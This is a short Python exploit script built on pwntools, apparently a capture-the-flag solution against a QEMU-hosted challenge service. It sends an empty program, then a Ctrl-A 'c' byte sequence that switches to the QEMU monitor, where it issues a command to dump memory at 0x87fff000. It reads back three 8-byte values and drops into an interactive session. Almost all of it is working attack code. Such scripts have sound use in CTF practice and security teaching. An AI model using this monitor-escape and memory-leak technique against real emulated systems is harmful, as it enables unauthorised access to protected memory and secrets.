#!/usr/bin/env python3

from pwn import *

context.terminal = ["foot", "-e", "sh", "-c"]

# exe = ELF('BASE_COMMIT_INFO', checksec=False)
# libc = ELF('libc.so.6', checksec=False)
# context.binary = exe

info = log.info

s    = lambda data, proc=None, **kw: (proc or p).send(data, **kw)
sa   = lambda delim, data=b"", proc=None, **kw: (proc or p).sendafter(delim, data, **kw)
sl   = lambda data=b"", proc=None, **kw: (proc or p).sendline(data, **kw)
sla  = lambda delim, data=b"", proc=None, **kw: (proc or p).sendlineafter(delim, data, **kw)
sn   = lambda num, proc=None, **kw: (proc or p).send(str(num).encode(), **kw)
sna  = lambda delim, num, proc=None, **kw: (proc or p).sendafter(delim, str(num).encode(), **kw)
sln  = lambda num, proc=None, **kw: (proc or p).sendline(str(num).encode(), **kw)
slna = lambda delim, num, proc=None, **kw: (proc or p).sendlineafter(delim, str(num).encode(), **kw)
ru   = lambda delim, proc=None, **kw: (proc or p).recvuntil(delim, **kw)
rl   = lambda proc=None, **kw: (proc or p).recvline(**kw)
r    = lambda numb=4096, proc=None, **kw: (proc or p).recv(numb, **kw)


def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''


        c
        ''')
        sleep(1)


if args.REMOTE:
    p = remote('')
else:
    p = remote('0', 1337)

slna(b'Send the byte length of your program on the first line, then the raw bytes', 0)
sla(b'panic: exec', b'\x01c')
sla(b'qemu)', b'x/10xg 0x87fff000')
load = b''
ru(b'0000000087fff000: ')
load = p64(int(r(18), 16))

r(1)

load += p64(int(r(18), 16))

ru(b'0000000087fff010: ')

load += p64(int(r(18), 16))
print(load)

p.interactive()
